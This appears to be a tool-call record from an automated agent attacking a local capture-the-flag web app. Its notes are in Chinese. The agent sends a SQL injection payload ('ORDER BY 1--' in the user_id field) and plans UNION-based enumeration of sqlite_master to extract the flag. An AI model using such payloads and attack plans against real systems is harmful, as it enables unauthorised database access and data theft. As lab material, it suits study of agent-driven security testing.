# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 用ORDER BY探测user_id注入点列数

## Params

```json
{"@action":"directly_call_tool","directly_call_expectations":"~3s, 根据响应差异判断列数与回显位","directly_call_tool_name":"do_http_request","directly_call_tool_params":{"keyword":"flag","method":"POST","post-params":"username=test\u0026user_id=10032' ORDER BY 1--\u0026password=test","redirect-times":0,"regexp-match":"(flag\\{|error|SQL|syntax|Welcome|dashboard)","show-request":"yes","timeout":10,"url":"http://127.0.0.1:32804/password/test"},"human_readable_thought":"用ORDER BY探测user_id注入点列数","identifier":"sqli_order_by_column_count","next_movements":[{"content":"通过ORDER BY/UNION NULL确定user_id注入点列数与回显位","id":"sqli_union_column_enum","op":"add"},{"content":"基于回显位查询sqlite_master/敏感表提取flag","id":"sqli_extract_schema_flag","op":"add"}]}
```

